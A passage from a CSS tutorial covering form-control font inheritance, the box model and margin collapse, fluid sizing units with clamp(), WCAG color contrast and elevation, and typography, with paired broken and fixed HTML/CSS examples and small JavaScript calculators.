<button class="broken-reset" type="button">Deploy Cluster</button>
<!-- Warning: all: unset turns <button> into display: inline with ZERO focus ring for keyboard users! -->
```

```css
body {
    font-family: "Inter", system-ui, sans-serif;
    color: #e2e8f0;
}

.broken-reset {
    all: unset;
}
/* Result: Inherits font & color, BUT loses button box, cursor, and WCAG 2.4.7 focus indicator! */
```

#### 2. Optimal: Targeted `font: inherit; color: inherit` on Form Controls **Preserves Focus & Semantics**

Inheritance only applies when **no rule matches the element directly**. The browser's User-Agent stylesheet explicitly sets `button, input, select, textarea { font: ...; color: buttontext; }`, which wins over inherited `body` values! Declaring `font: inherit; color: inherit;` explicitly enters the Author origin and pulls from the parent cleanly.

```html
<p>Body paragraph in Inter</p>
<button class="clean-btn" type="button">Deploy Cluster</button>
<!-- Computed on <button>: font-family = "Inter", font-size = 16px, color = #e2e8f0, focus-visible ring intact -->
```

```css
body {
    font-family: "Inter", system-ui, sans-serif;
    font-size: 1rem;
    color: #e2e8f0;
}

/* Minimal modern form-control typography inheritance */
button,
input,
select,
textarea {
    font: inherit;
    color: inherit;
}
/* Author rule beats User-Agent `button` rule while preserving display, focus ring, and semantics */
```

---

<a id="7-the-box-model-and-sizing"></a>

## 7. The Box Model, `box-sizing` & Margin Collapse

### Theory

- **Spec Default `box-sizing`** `content-box` <!-- bad -->
- **Universal Best Practice** `border-box` <!-- great -->
- **Adjacent Vertical Margins** `max(M1, M2)` <!-- ok -->
- **`outline` Layout Impact** `0 px (no reflow)` <!-- great -->

Every element in the Render Tree is a rectangular box composed of four concentric layers from inside out: **Content → Padding → Border → Margin**.

1. **`box-sizing: content-box` (Legacy CSS Default):** `width: 300px` sets *only* the inner content area. Adding `padding: 20px` and `border: 2px solid` inflates the real outer border-box width to `300 + 20 + 20 + 2 + 2 = 344px`, causing `width: 100%` inputs with padding to overflow their parent!
2. **`box-sizing: border-box` (Universal Reset Standard):** `width: 300px` measures from outer border edge to outer border edge. Adding `padding: 20px` and `border: 2px` shrinks the inner content width to `256px` while keeping the total rendered box locked at `300px`.
3. **Vertical Margin Collapse (Normal Block Flow Only):**
   - **Adjacent siblings:** If `<p>` has `margin-bottom: 24px` and the next `<h2>` has `margin-top: 40px`, the gap between them is **not** `64px` — their margins collapse into `max(24px, 40px) = 40px`! (If one is `+32px` and one is `-12px`, they sum to `20px`; if both are negative `-16px` and `-28px`, the more negative `-28px` wins.)
   - **Parent & first/last child:** If a parent `<div>` has **zero top border, zero top padding**, and is not a BFC/Flex/Grid container, its first child's `margin-top: 32px` *leaks outside the parent* and pushes the entire parent down!
   - **Where margins NEVER collapse:** Horizontal (`left`/`right`) margins never collapse, and margins inside **Flexbox**, **CSS Grid**, or across a **Block Formatting Context (`display: flow-root`, `overflow: auto`)** boundary never collapse.
4. **Borders vs Outlines:** `border` participates in the box model and consumes layout width/height; `outline` (plus `outline-offset`) paints *outside* the border box on the paint layer with **zero layout shift**, making it ideal for `:focus-visible` rings.

```text
Example 1: `content-box` vs `border-box` for `width: 300px; padding: 20px; border: 2px solid`

A. content-box (outer border-box = 344px):
  |<-- 2px -->|<-- 20px -->|<------ 300px content ------>|<-- 20px -->|<-- 2px -->|  ==> 344px total!

B. border-box (outer border-box = 300px):
  |<---------------------------- 300px declared width --------------------------->|
  |<-- 2px -->|<-- 20px -->|<------ 256px content ------>|<-- 20px -->|<-- 2px -->|  ==> 300px total!
```

> **Analogy** 📦
>
> **Picture it — shipping boxes vs picture frames**
>
> **`border-box`** is how airlines measure carry-on luggage: *"55 cm external limit"* includes the hard plastic shell (`border`) and foam lining (`padding`). **`content-box`** measures only the empty cavity inside — wrap thicker foam around your laptop and suddenly your bag no longer fits the overhead bin! And **margin collapse** is personal space: if Alice wants `1 meter` of space around her and Bob wants `1.5 meters`, they can stand `1.5 meters` apart (`max(1, 1.5)`), not `2.5 meters`, and both constraints are satisfied.

> **Interactive animation:** `t07-box-model`

```javascript
// Exact CSS box outer width & vertical block margin-collapse formulas
function boxOuterWidth(width, paddingX, borderX, boxSizing) {
    return boxSizing === "border-box" ? width : width + paddingX * 2 + borderX * 2;
}

function collapsedMargin(m1, m2) {
    if (m1 >= 0 && m2 >= 0) return Math.max(m1, m2);
    if (m1 < 0 && m2 < 0) return Math.min(m1, m2);
    return m1 + m2;
}

console.log(boxOuterWidth(300, 20, 2, "content-box")); // 344
console.log(boxOuterWidth(300, 20, 2, "border-box"));  // 300
console.log(collapsedMargin(24, 40), collapsedMargin(32, -12), collapsedMargin(-16, -28)); // 40 20 -28
```

- **Strength — `*, *::before, *::after { box-sizing: border-box; }` makes percentage + pixel math intuitive.** `width: 50%; padding: 16px;` fits two columns side by side cleanly without `calc(50% - 32px)`.
- **Weakness — Inline elements (`<span>`, `<a>`) ignore `width`, `height`, and vertical `margin`.** Applying `padding-top: 20px` on an inline `<span>` paints the background upward over the line above without pushing neighboring lines apart!

> **Tip**
>
> To stop a child's `margin-top` from leaking out through the top of a borderless parent card, add `display: flow-root;` on the parent (instead of the old `padding-top: 1px` or `overflow: hidden` hacks, which clip shadows and dropdowns).

### Questions

1. Fix a Leaking Child `margin-top` That Pushes a Hero Banner Away From the Viewport Top

```text
Scenario: `<section class="hero">` has `background: #111827` and no top padding/border. Inside it sits `<h1>Welcome</h1>` with default User-Agent `margin-top: 21.44px`.
Mystery bug: Instead of 21.44px of dark background above "Welcome", a white 21.44px gap appears ABOVE the entire `.hero` section!
Compare the old `overflow: hidden` hack vs modern `display: flow-root` (or explicit container padding + child margin reset).
```

#### 1. Baseline: Uncontained Block Parent **Child Margin Leaks Outside `.hero`**

With zero border and zero padding between `.hero`'s top edge and `<h1>`'s top margin, CSS2.1 collapses the child's margin *with* the parent's top margin!

```html
<section class="hero-leaky">
    <h1>Zero-Trust Mesh</h1>
</section>
<!-- Bug: 21.44px white stripe appears ABOVE .hero-leaky instead of dark background space inside it! -->
```

```css
.hero-leaky {
    background: #111827;
}

.hero-leaky h1 {
    margin-top: 24px;
}
/* Computed hero offsetTop = 24px (margin escaped through borderless/paddingless parent top edge!) */
```

#### 2. Optimal: Establish a Block Formatting Context (`display: flow-root`) or Own Spacing on Parent **0 Margin Leak + No Clipping**

`display: flow-root` creates a lossless Block Formatting Context so internal margins never escape, without clipping `position: absolute` popovers or box-shadows the way `overflow: hidden` does. Even cleaner in component design: zero child margins and control inner rhythm with container `padding` + `gap`!

```html
<section class="hero-clean">
    <h1>Zero-Trust Mesh</h1>
    <p>Encrypted east-west traffic across every workload.</p>
</section>
<!-- Rendered: .hero-clean sits flush at y = 0 with clean 48px internal dark padding -->
```

```css
*,
*::before,
*::after {
    box-sizing: border-box;
}

.hero-clean {
    display: flow-root; /* Contains any internal block margins without clipping overflow */
    padding-block: 48px;
    padding-inline: 24px;
    background: #111827;
}

.hero-clean > :first-child {
    margin-block-start: 0;
}
/* Computed hero offsetTop = 0px; internal spacing = exact 48px */
```

> **Interactive animation:** `q07-margin-collapse-leak`

2. Hover/Focus Ring Without `2px` Button Jitter

```text
Scenario: Adding `border: 2px solid #38bdf8` only on `.btn:focus-visible` shifts neighboring buttons by 4px (`content-box`) or squeezes inner text by 4px (`border-box`).
Eliminate all layout jitter on focus and active states.
```

#### 1. Baseline: Adding `border-width` Only on `:focus-visible` **4px Layout Jitter**

Changing `border-width` from `0` to `2px` triggers a Layout reflow and shifts text or siblings.

```html
<div class="actions">
    <button class="btn-jitter" type="button">Cancel</button>
    <button class="btn-jitter" type="button">Confirm</button>
</div>
<!-- Tabbing onto Cancel shifts Confirm horizontally by 4px! -->
```

```css
.btn-jitter {
    padding: 8px 16px;
    border: 0;
}

.btn-jitter:focus-visible {
    border: 2px solid #38bdf8;
}
/* Layout invalidated on every Tab keypress! */
```

#### 2. Optimal: `outline` + `outline-offset` (Zero Box Geometry Change) **0px Reflow + High-Contrast Safe**

Use `outline` with `outline-offset: 2px` (and if you also want a colored border swap, keep a permanent `border: 1px solid transparent` on the base state so `border-width` never changes).

```html
<div class="actions">
    <button class="btn-steady" type="button">Cancel</button>
    <button class="btn-steady" type="button">Confirm</button>
</div>
<!-- Tabbing across buttons causes 0.00px layout shift and remains visible in Windows High Contrast Mode -->
```

```css
.btn-steady {
    padding: 8px 16px;
    border: 1px solid transparent;
    border-radius: 6px;
    background: #1e293b;
}

.btn-steady:focus-visible {
    outline: 2px solid #38bdf8;
    outline-offset: 2px;
}
/* Paint-only change: box width and height remain 100% identical across all states */
```

---

<a id="8-sizing-units-and-fluid-values"></a>

## 8. Sizing Units, Viewport Units & Fluid Math

### Theory

- **Typography & Spacing Unit** `rem` <!-- great -->
- **Borders & Hairlines** `px` <!-- good -->
- **Mobile Full-Height Viewport** `100dvh / min-height: 100svh` <!-- great -->
- **`font-size: 16px` on `html` or `vw`-Only Font** `Breaks User Zoom!` <!-- bad -->

Choosing the right CSS unit determines whether your interface honors a low-vision user's browser font-size preference, adapts smoothly between a `320px` phone and a `2560px` monitor, and avoids mobile address-bar cutoffs.

1. **`px` (CSS Reference Pixel):** An angular visual unit (`~1/96th` of an inch at arm's length, mapped to `2×` or `3×` physical hardware pixels on Retina screens). Great for `1px` borders and shadows; **bad for `font-size`**, because overriding `html { font-size: 16px; }` ignores a user who set their browser default font size to `20px` or `24px`!
2. **`rem` vs `em`:**
   - **`rem` (Root `em`):** Always relative to the root `<html>` font size (`1rem = 16px` at default browser settings, or `20px` if the user chose Large text). Use `rem` for `font-size`, page spacing, and media query breakpoints!
   - **`em` (Local `em`):** For `font-size`, `em` multiplies the *parent's* `font-size` (causing dangerous compounding: `0.85em` nested three levels deep shrinks to `0.85³ = 0.614`!). For `padding`, `border-radius`, or `gap` *on the element itself*, `em` multiplies the **element's own `font-size`**, making pill badges and buttons scale proportionally with their text!
3. **Character & Line Units (`ch`, `lh`):** `1ch` equals the advance width of the `"0"` glyph in the current font (`max-width: 65ch` enforces optimal 60–75 character reading measure); `1lh` equals one computed `line-height`.
4. **Modern Dynamic Viewport Units (`svh`, `lvh`, `dvh`):** Classic `100vh` equals the **largest** viewport height (assuming the mobile browser URL bar is collapsed), which pushes bottom buttons *behind* the visible address bar on initial load!
   - `100svh` (*Small* Viewport Height): safe visible height when mobile toolbars are expanded.
   - `100lvh` (*Large* Viewport Height): height when toolbars retract.
   - `100dvh` (*Dynamic* Viewport Height): updates live as toolbars expand/retract (use `min-block-size: 100dvh` for full-screen app shells).
5. **CSS Math Functions (`calc()`, `min()`, `max()`, `clamp()`):**
   - `clamp(min, preferred, max)` resolves to `max(MIN, min(PREFERRED, MAX))`.
   - Always include a **`rem` term inside fluid `clamp()` typography** — e.g. `clamp(1.25rem, 2vw + 0.75rem, 2.25rem)` — never pure `clamp(1.25rem, 4vw, 2.25rem)` or pure `font-size: 4vw`, because pure `vw` ignores `Ctrl +` / browser font zoom!

```text
Example 1: Evaluating `font-size: clamp(1rem, 2vw + 0.625rem, 1.75rem)` (assuming 1rem = 16px -> min=16px, +10px, max=28px)

1. At 320px mobile viewport:
   preferred = (0.02 * 320) + 10 = 16.4px  --> between 16px and 28px --> 16.4px
2. At 750px tablet viewport:
   preferred = (0.02 * 750) + 10 = 25.0px  --> between 16px and 28px --> 25.0px
3. At 1200px desktop viewport:
   preferred = (0.02 * 1200) + 10 = 34.0px --> clamped at max 28px   --> 28.0px
```

> **Analogy** 📏
>
> **Picture it — rubber bands with safety stops**
>
> `px` is a rigid steel rod. `%` and `vw` are unguarded elastic bands that snap too tiny on a watch and stretch comically giant on an ultrawide TV. `clamp(min, preferred, max)` is an elastic strap fitted with mechanical floor and ceiling stops: it glides smoothly across normal screens and locks cleanly at both extremes.

> **Interactive animation:** `t08-fluid-clamp`

```javascript
// Exact CSS `clamp(min, slopeVw + interceptPx, max)` evaluator across viewports
function evalClampPx(minPx, slopeVw, interceptPx, maxPx, viewportPx) {
    const preferred = (slopeVw / 100) * viewportPx + interceptPx;
    return Math.max(minPx, Math.min(preferred, maxPx));
}

// Evaluates clamp(16px, 2vw + 10px, 28px) at 320px, 750px, and 1200px
console.log([320, 750, 1200].map((vw) => evalClampPx(16, 2, 10, 28, vw))); // [ 16.4, 25, 28 ]
```

- **Strength — `min(100% - 2rem, 72rem)` replaces three wrapper rules with one line.** Setting `inline-size: min(100% - 2rem, 72rem); margin-inline: auto;` gives a centered max-width container with automatic `1rem` side gutters on mobile.
- **Weakness — `100vw` includes the desktop vertical scrollbar width!** Declaring `width: 100vw` on a full-bleed banner when a `15px` OS scrollbar is visible causes an immediate `15px` unwanted horizontal page scrollbar — use `width: 100%` (or `100cqi` inside a root container) instead.

> **Warning**
>
> Never write `html { font-size: 62.5%; }` or `html { font-size: 10px; }` just to make `1rem = 10px` mental math easier in new codebases that integrate third-party UI components — any external component expecting `1rem ≈ 16px` instantly shrinks by `37.5%`! Leave `<html>` at the user's `100%` default and use custom property tokens (`--space-3: 0.75rem`).

### Questions

1. Fix Mobile Chat Composer Clipped Behind iOS/Android Address Bar (`100vh` vs `100dvh`)

```text
Scenario: A mobile support chat uses `height: 100vh` with a sticky bottom message input.
Bug on iOS Safari & Chrome Android: On initial page load while the browser URL toolbar is visible (~68px tall), the "Send" input bar at the bottom is pushed off-screen behind the browser UI!
Fix the full-height shell with progressive fallback for older browsers.
```

#### 1. Baseline: `height: 100vh` Shell **Bottom Input Hidden Behind Mobile URL Bar**

`100vh` measures the *large* retracted-toolbar viewport, overflowing the visible screen by `~56–76px` whenever the URL bar is shown.

```html
<div class="chat-shell-bug">
    <div class="messages">Message history...</div>
    <form class="composer"><input name="msg" aria-label="Message" /><button>Send</button></form>
</div>
<!-- Mobile initial render: .composer sits 68px below visible bottom edge! -->
```

```css
.chat-shell-bug {
    display: flex;
    flex-direction: column;
    height: 100vh;
}
.messages {
    flex: 1;
    overflow-y: auto;
}
/* Overflow defect: bottom 68px clipped behind mobile browser chrome */
```

#### 2. Optimal: Cascaded `100vh` Fallback + `100dvh` Dynamic Viewport **Always Visible Bottom Bar**

Declare `block-size: 100vh` first and immediately follow with `block-size: 100dvh` (plus `env(safe-area-inset-bottom)` padding for home-indicator notches). Browsers that understand `dvh` override `100vh`; older engines fall back gracefully.

```html
<div class="chat-shell">
    <div class="messages">Message history...</div>
    <form class="composer"><input name="msg" aria-label="Message" /><button>Send</button></form>
</div>
<!-- Mobile initial render: .composer sits flush above visible browser toolbar and notch safe-area -->
```

```css
.chat-shell {
    display: flex;
    flex-direction: column;
    block-size: 100vh;  /* Fallback for legacy engines */
    block-size: 100dvh; /* Adapts to visible viewport height dynamically */
}

.messages {
    flex: 1;
    min-block-size: 0;
    overflow-y: auto;
}

.composer {
    padding: 0.75rem 1rem calc(0.75rem + env(safe-area-inset-bottom, 0px));
    border-top: 1px solid #28303a;
}
/* Result: Zero clipped controls whether URL bar is expanded or collapsed */
```

> **Interactive animation:** `q08-viewport-dvh`

2. Accessible Fluid Heading Scale That Passes WCAG 1.4.4 `200%` Text Zoom

```text
Scenario: A designer asks for `h1` to scale smoothly from `28px` (`1.75rem`) at `360px` viewport width up to `52px` (`3.25rem`) at `1320px` viewport width.
Compare `font-size: 4vw` against an accessible `rem + vw` `clamp()` formula when a user zooms text to 200%.
```

#### 1. Baseline: Pure `vw` Typography (`font-size: 4vw`) **Fails WCAG 1.4.4 Browser Zoom**

Pure `vw` depends *only* on window pixel width: pressing `Cmd/Ctrl +` up to `200%` (which halves CSS viewport width in `px` proportionally while doubling pixel size) leaves pure `vw` text **completely unchanged in physical size**!

```html
<h1 class="hero-title-vw">Distributed Consensus</h1>
<!-- At 1200px viewport & 100% zoom: 4vw = 48px -->
<!-- At 1200px window & 200% browser zoom: CSS viewport = 600px -> 4vw = 24 CSS px * 2x zoom = STILL 48 physical px! -->
```

```css
/* WCAG 1.4.4 FAILURE: user cannot zoom text via browser zoom! */
.hero-title-vw {
    font-size: 4vw;
}
/* Also shrinks to an unreadable 12.8px on a 320px narrow screen */
```

#### 2. Optimal: Mixed `rem + vw` `clamp()` Formula **Smooth Fluid Scale + Full 200% Zoom**

Slope `= (52 - 28) / (1320 - 360) = 24 / 960 = 0.025` (`2.5vw`). Intercept `= 28 - (0.025 * 360) = 19px = 1.1875rem`. Because `1.1875rem` and the `rem` bounds scale with user font settings and browser zoom, 200% zoom enlarges the heading cleanly.

```html
<h1 class="hero-title-fluid">Distributed Consensus</h1>
<!-- 360px @ 100% zoom -> 28px (1.75rem) | 840px -> 40px (2.5rem) | 1320px -> 52px (3.25rem) -->
<!-- 1200px window @ 200% zoom -> CSS viewport 600px: 2.5vw(15px) + 1.1875rem(19px) = 34 CSS px * 2x = 68 physical px! -->
```

```css
.hero-title-fluid {
    /* Exact linear ramp: 1.75rem @ 360px -> 3.25rem @ 1320px */
    font-size: clamp(1.75rem, 2.5vw + 1.1875rem, 3.25rem);
    line-height: 1.12;
}
/* Smoothly fluid across devices AND passes WCAG 1.4.4 200% zoom verification */
```

---

<a id="9-colors-backgrounds-borders-and-shadows"></a>

## 9. Colors, Gradients, Borders & Shadows

### Theory

- **WCAG AA Normal Text** `>= 4.5 : 1` <!-- great -->
- **WCAG AA Large Text / UI** `>= 3.0 : 1` <!-- good -->
- **Modern Space-Separated RGB** `rgb(56 189 248 / 0.2)` <!-- great -->
- **Low-Contrast Placeholder** `< 2.5 : 1` <!-- bad -->

Visual hierarchy on the web comes from intentional contrast, layered surface colors, subtle borders, directional gradients, and realistic multi-layer elevation shadows.

1. **Modern CSS Color Notations:**
   - **Hex (`#0f172a`, `#0f172acc`):** Compact 6-digit sRGB (`#RRGGBB`) or 8-digit with alpha (`#RRGGBBAA`).
   - **Space-Separated `rgb()` & `hsl()`:** Modern CSS Color 4 unifies syntax without `rgba()`/`hsla()` aliases — write `rgb(56 189 248 / 0.18)` or `hsl(199 93% 60% / 18%)`.
   - **Perceptual `oklch(L C H / alpha)`:** Unlike `hsl()`, where `50%` lightness yellow looks blindingly bright and `50%` lightness blue looks dark, `oklch(0.72 0.14 210)` keeps **perceived lightness (`L`) uniform** across every hue angle `H`!
   - **`currentColor` Keyword:** Resolves to the element's computed `color` property, letting inline SVG icons, borders, and dividers match surrounding text color automatically across hover and dark-mode states.
2. **WCAG Contrast Invariants:** Normal body text (`< 18pt` / `24px`, or `< 14pt` / `18.66px` bold) requires at least **`4.5 : 1`** contrast against its background (`7.0 : 1` for AAA). Large headings and essential non-text UI boundaries (input borders, icons) require at least **`3.0 : 1`**.
3. **Backgrounds & Gradients (`background-image`):** CSS gradients (`linear-gradient()`, `radial-gradient()`, `conic-gradient()`) are generated **images**, not `background-color` values, which means you can stack multiple comma-separated layers (e.g. a top corner `radial-gradient` spotlight over a `linear-gradient` card base) and size/repeat them with `background-size` and `background-position`.
4. **Concentric `border-radius` & Multi-Layer `box-shadow`:**
   - When an outer card with `padding: 12px` wraps an inner thumbnail, giving both `border-radius: 16px` looks pinched and awkward. Use **concentric radii**: `R_outer = R_inner + padding` (e.g. `20px` outer, `8px` inner with `12px` padding).
   - Realistic elevation pairs a tight ambient contact shadow (`0 1px 2px rgb(0 0 0 / 0.25)`) with a soft diffused key-light shadow (`0 12px 28px -6px rgb(0 0 0 / 0.45)`) plus a `1px` top highlight border on dark surfaces.

```text
Example 1: Concentric Corner Radius Geometry

+--------------------------------------+  <-- Outer card: border-radius = 20px, padding = 12px
|   12px padding                       |
|   +------------------------------+   |  <-- Inner media: border-radius = 20px - 12px = 8px
|   |  Shared center of curvature! |   |
|   +------------------------------+   |
+--------------------------------------+
Rule: inner-radius = max(0px, outer-radius - padding)
```

> **Analogy** 💡
>
> **Picture it — studio lighting on dark slate**
>
> On white paper, elevation comes purely from cast drop shadows underneath a card. On dark `#0b0d10` surfaces, black shadows nearly vanish into the dark floor — real depth on dark UIs comes from **three cues working together**: stepping the card surface slightly lighter (`#0b0d10 → #11151a → #171c22`), catching overhead light on a `1px` semi-transparent top/outer border (`rgb(255 255 255 / 0.08)`), and grounding the base with a negative-spread `box-shadow`.

> **Interactive animation:** `t09-color-contrast-elevation`

```javascript
// Exact WCAG 2.1 relative luminance and contrast ratio calculation
function srgbToLinear(c8) {
    const c = c8 / 255;
    return c <= 0.04045 ? c / 12.92 : Math.pow((c + 0.055) / 1.055, 2.4);
}
function luminance([r, g, b]) {
    return 0.2126 * srgbToLinear(r) + 0.7152 * srgbToLinear(g) + 0.0722 * srgbToLinear(b);
}
function contrastRatio(rgb1, rgb2) {
    const l1 = luminance(rgb1);
    const l2 = luminance(rgb2);
    return Number(((Math.max(l1, l2) + 0.05) / (Math.min(l1, l2) + 0.05)).toFixed(2));
}

// Slate-400 (#94a3b8) vs Slate-900 (#0f172a) -> passes WCAG AA (4.5:1)
console.log(contrastRatio([148, 163, 184], [15, 23, 42])); // 6.96
// Slate-600 (#475569) vs Slate-900 (#0f172a) -> FAILS WCAG AA!
console.log(contrastRatio([71, 85, 105], [15, 23, 42]));   // 2.36
```

- **Strength — `currentColor` eliminates duplicate icon color rules.** Setting `stroke="currentColor"` on an inline SVG lets `.btn:hover { color: #5eead4; }` tint both label text and icon simultaneously.
- **Weakness — `opacity: 0.5` on a card dims *every* descendant.** Lowering element `opacity` fades child text and buttons together, wrecking contrast; use alpha channels on `background-color` or `border-color` (`rgb(255 255 255 / 0.06)`) instead.

> **Tip**
>
> Use **negative spread** (`box-shadow: 0 14px 28px -8px rgb(0 0 0 / 0.55)`) to tuck a shadow cleanly *under* the bottom edge of a card instead of bleeding fuzzy grey halos out of the left and right sides.

### Questions

1. Concentric Card with `currentColor` Icon Badge and WCAG-Compliant Dark Elevation

```text
Scenario: Fix a dark-mode feature card that suffers from:
  1. Pinched corners (both outer card and inner screenshot use `border-radius: 16px` with `12px` padding).
  2. Muted copy `#475569` on `#0f172a` (`2.36:1` contrast, failing WCAG AA `4.5:1`).
  3. Hardcoded SVG `stroke="#94a3b8"` that fails to highlight when the link is hovered.
```

#### 1. Baseline: Non-Concentric Radii + Low-Contrast Text + Hardcoded SVG Color **2.36:1 Fail + Pinched Corners**

Equal outer/inner radii create uneven corner thickness, `#475569` fails WCAG AA, and hardcoded SVG stroke desynchronizes icon hover state.

```html
<article class="card-bad">
    <img class="thumb-bad" src="/shots/trace.avif" width="640" height="360" alt="Distributed trace waterfall" />
    <p class="summary-bad">Inspect p99 span bottlenecks across 40 microservices.</p>
    <a class="cta-bad" href="/traces">
        <span>Open Traces</span>
        <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="#94a3b8" stroke-width="2">
            <path d="M5 12h14M13 6l6 6-6 6" />
        </svg>
    </a>
</article>
<!-- Audit: summary contrast = 2.36:1 (FAIL); SVG stays grey when link text turns teal on hover -->
```

```css
.card-bad {
    padding: 12px;
    border-radius: 16px;
    background: #0f172a;
}
.thumb-bad {
    border-radius: 16px; /* Pinched mismatch against 12px padding! */
}
.summary-bad {
    color: #475569; /* 2.36:1 contrast on #0f172a -> WCAG failure */
}
```

#### 2. Optimal: Concentric `--radius` Math + `6.96:1` Contrast + `stroke="currentColor"` **WCAG AA + Crisp Depth**

Compute `--inner-radius: calc(var(--outer-radius) - var(--pad))`, upgrade secondary prose to `#94a3b8` (`6.96:1`), layer a subtle radial highlight + hairline border + negative-spread shadow, and bind SVG `stroke="currentColor"`.

```html
<article class="card-clean">
    <img class="thumb-clean" src="/shots/trace.avif" width="640" height="360" alt="Distributed trace waterfall" />
    <p class="summary-clean">Inspect p99 span bottlenecks across 40 microservices.</p>
    <a class="cta-clean" href="/traces">
        <span>Open Traces</span>
        <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" aria-hidden="true">
            <path d="M5 12h14M13 6l6 6-6 6" />
        </svg>
    </a>
</article>
<!-- Audit: contrast = 6.96:1 (PASS AA); concentric 20px / 8px corners; icon & text tint together -->
```

```css
.card-clean {
    --outer-radius: 20px;
    --pad: 12px;
    padding: var(--pad);
    border-radius: var(--outer-radius);
    border: 1px solid rgb(255 255 255 / 0.08);
    background:
        radial-gradient(circle at 100% 0%, rgb(45 212 191 / 0.1), transparent 55%),
        #0f172a;
    box-shadow:
        0 1px 2px rgb(0 0 0 / 0.3),
        0 14px 28px -8px rgb(0 0 0 / 0.55);
}

.thumb-clean {
    display: block;
    inline-size: 100%;
    block-size: auto;
    border-radius: calc(var(--outer-radius) - var(--pad)); /* 20px - 12px = 8px concentric */
}

.summary-clean {
    color: #94a3b8; /* 6.96:1 contrast against #0f172a */
}

.cta-clean {
    display: inline-flex;
    align-items: center;
    gap: 6px;
    color: #2dd4bf;
}
.cta-clean:hover {
    color: #5eead4; /* Automatically updates SVG stroke via currentColor */
}
```

> **Interactive animation:** `q09-concentric-elevation`

2. Pure-CSS Progress Ring Using `conic-gradient()`

```text
Scenario: Render a lightweight 75% quota-usage donut ring (`64x64px`) without loading a charting library or writing JavaScript canvas code.
```

#### 1. Baseline: Heavy JS Canvas / External Chart Library **Unnecessary JS Bundle**

Importing a 45 KB chart library for a static or CSS-variable-driven status ring bloats parse and hydration cost.

```html
<!-- Heavy approach: requires client JS execution before anything paints -->
<canvas id="quota-chart" width="64" height="64"></canvas>
<!-- Initial SSR paint: blank 64x64 hole until JS bundle downloads and executes -->
```

```javascript
// Client-only imperative drawing adds bundle weight and hydration delay
const pct = 75;
const deg = (pct / 100) * 360;
console.log(`Arc sweep: ${deg}deg`); // Arc sweep: 270deg
```

#### 2. Optimal: `conic-gradient()` + `--pct` Custom Property + Radial Mask/Center Cutout **Zero JS + Instant SSR Paint**

Drive `conic-gradient(#2dd4bf calc(var(--pct) * 1%), #1e293b 0)` from a single `--pct` variable and expose the exact value accessibly via `role="progressbar"` (or `<meter>`).

```html
<div
    class="quota-ring"
    role="progressbar"
    aria-label="Storage quota used"
    aria-valuenow="75"
    aria-valuemin="0"
    aria-valuemax="100"
    style="--pct: 75">
    <span>75%</span>
</div>
<!-- Paints on frame 1 from pure HTML + CSS; assistive tech announces "Storage quota used, 75%" -->
```

```css
.quota-ring {
    --pct: 0;
    display: grid;
    place-items: center;
    inline-size: 64px;
    block-size: 64px;
    border-radius: 50%;
    background:
        radial-gradient(closest-side, #0f172a 76%, transparent 77% 100%),
        conic-gradient(#2dd4bf calc(var(--pct) * 1%), #1e293b 0);
    font-size: 0.8125rem;
    font-weight: 700;
    font-variant-numeric: tabular-nums;
}
/* Updating style="--pct: 75" sweeps 270deg of teal arc cleanly in pure CSS */
```

---

<a id="10-typography-and-text-layout"></a>

## 10. Typography, Web Fonts & Text Layout

### Theory

- **Optimal Reading Measure** `45–75 ch` <!-- great -->
- **Body `line-height` (Unitless!)** `1.5 – 1.7` <!-- great -->
- **Heading `line-height`** `1.1 – 1.25` <!-- good -->
- **Fixed `line-height: 24px` on `body`** `Crushes Child Headings!` <!-- bad -->

Ninety percent of most web interfaces is text. Clean typography boils down to resilient system-fallback stacks, non-blocking `@font-face` loading, unitless `line-height` inheritance, comfortable line lengths (`ch`), and modern wrapping rules.

1. **Always Declare Unitless `line-height` (`1.6`, Never `24px` or `150%`!):** When you write `body { font-size: 16px; line-height: 24px; }` (or `150%`), children inherit the **computed pixel value `24px`**! A `36px` `<h1>` inside `<body>` gets crammed into a `24px` line box and its lines collide vertically. When you write `body { line-height: 1.6; }`, children inherit the **raw multiplier `1.6`** and compute `1.6 × their own font-size`!
2. **Reading Measure (`max-inline-size: 65ch`):** Lines wider than `~75–80` characters force the reader's eye to lose track while jumping back to the next line's left edge; lines narrower than `~40ch` hyphenate and break rhythm constantly.
3. **`@font-face` & `font-display`:**
   - Always serve modern **`woff2`** (Brotli-compressed, universally supported).
   - `font-display: swap` paints fallback system text immediately (0 ms invisible text, avoiding **FOIT** — Flash of Invisible Text) and swaps in the custom font once loaded.
   - `font-display: optional` uses the custom font if cached or fetched within `~100ms`, otherwise keeps the fallback for that page view so **zero layout shift (FOUT)** occurs.
4. **Modern Wrapping & Truncation:**
   - `text-wrap: balance` equalizes line lengths across 2–4 line headings so you never end up with a lonely single orphan word on the last line.
   - `text-wrap: pretty` prevents typographic orphans at the end of body paragraphs.
   - `overflow-wrap: break-word` breaks long URLs or hashes (`0x9f8c...`) only when a single token would otherwise overflow its container.
   - Single-line ellipsis requires three properties together: `white-space: nowrap; overflow: hidden; text-overflow: ellipsis;` (multi-line clamp uses `display: -webkit-box; -webkit-box-orient: vertical; -webkit-line-clamp: 2; overflow: hidden;`).

```text
Example 1: Why Fixed `line-height: 24px` Collides Multi-Line Headings

A. Broken (`body { font-size: 16px; line-height: 24px }`):
   Child <h1> has `font-size: 36px`, inherits fixed `24px` line box!
   Line 1 (36px tall glyphs)  ==================
   Line 2 (starts 24px down!) ==================  <-- 12px vertical glyph collision!

B. Clean (`body { font-size: 16px; line-height: 1.5 }`):
   Child <h1> inherits multiplier `1.5` -> 36px * 1.5 = 54px line box (tighten headings to 1.15 -> 41.4px).
```

> **Analogy** 📖
>
> **Picture it — ruled notebook paper**
>
> Setting `line-height: 24px` on `body` prints fixed `6 mm` college-ruled lines across every page of your binder — fine for small body notes, disastrous when you try to write a big poster title across two lines. Setting unitless `line-height: 1.5` tells every paragraph and heading to space its lines at **`1.5×` its own letter height**.

> **Interactive animation:** `t10-typography-measure`

```javascript
// Exact CSS line-height inheritance difference: length/percentage vs unitless number
function childLineBoxPx(parentFontPx, lineHeightSpec, childFontPx) {
    if (lineHeightSpec.endsWith("px")) {
        return parseFloat(lineHeightSpec); // Inherits fixed computed px!
    }
    return childFontPx * parseFloat(lineHeightSpec); // Inherits unitless factor!
}

// 36px <h1> inside 16px body: 24px crushes 36px glyphs; unitless 1.5 scales cleanly to 54px
console.log(childLineBoxPx(16, "24px", 36)); // 24
console.log(childLineBoxPx(16, "1.5", 36));  // 54
```

